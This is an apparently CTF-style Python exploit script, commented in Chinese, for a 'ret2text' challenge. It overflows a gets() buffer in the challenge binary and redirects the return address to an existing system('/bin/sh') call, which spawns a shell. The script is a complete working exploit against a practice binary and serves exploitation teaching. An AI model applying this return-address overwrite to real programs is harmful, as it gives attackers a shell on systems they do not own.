#!/usr/bin/env python3
"""ret2text —— 复用 .text 段里现成的 system("/bin/sh") 调用。

漏洞：main() 里 gets(buf)，buf 到 ebp 的距离是 0x6c，因此 0x6c+4 字节之后就是
main 的返回地址。程序本身在 secure() 中就有

    804863a: mov dword [esp], 0x8048763   ; "/bin/sh"
    8048641: call system@plt

所以不需要任何 gadget，把返回地址覆盖成 0x804863a 即可。
"""
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from capstone import CS_ARCH_X86, CS_MODE_32, Cs
from pwn import log, p32

from common import load, launch, need, prove

BIN = "challenges/ret2text/ret2text"
EBP_OFFSET = 0x6C          # main 中 buf 到 ebp 的距离（gdb：ebp-buf=0x6c）
RET_OFFSET = EBP_OFFSET + 4


def call_site(elf, func: str, callee: str) -> tuple[int, int]:
    """返回 (压参指令地址, call 指令地址)。"""
    start = elf.symbols[func]
    plt = elf.plt[callee]
    md = Cs(CS_ARCH_X86, CS_MODE_32)
    insns = list(md.disasm(elf.read(start, 0x100), start))
    for i, ins in enumerate(insns):
        if ins.mnemonic == "call" and ins.op_str == hex(plt):
            return insns[i - 1].address, ins.address
    raise SystemExit(f"[!] 在 {func}() 里没找到对 {callee}@plt 的调用")


def main() -> int:
    elf = load(BIN)
    mov_binsh, call_system = call_site(elf, "secure", "system")
    log.info("system@plt            = %#x", call_system)
    log.info("压参指令 mov [esp], … = %#x", mov_binsh)
    need("压参指令地址", mov_binsh, 0x0804863A)

    payload = b"A" * RET_OFFSET + p32(mov_binsh)
    log.info("payload = %d 字节填充 + p32(%#x)", RET_OFFSET, mov_binsh)

    sh = launch(BIN)
    sh.recvuntil(b"anything?")
    sh.sendline(payload)
    return 0 if prove(sh) else 1


if __name__ == "__main__":
    raise SystemExit(main())
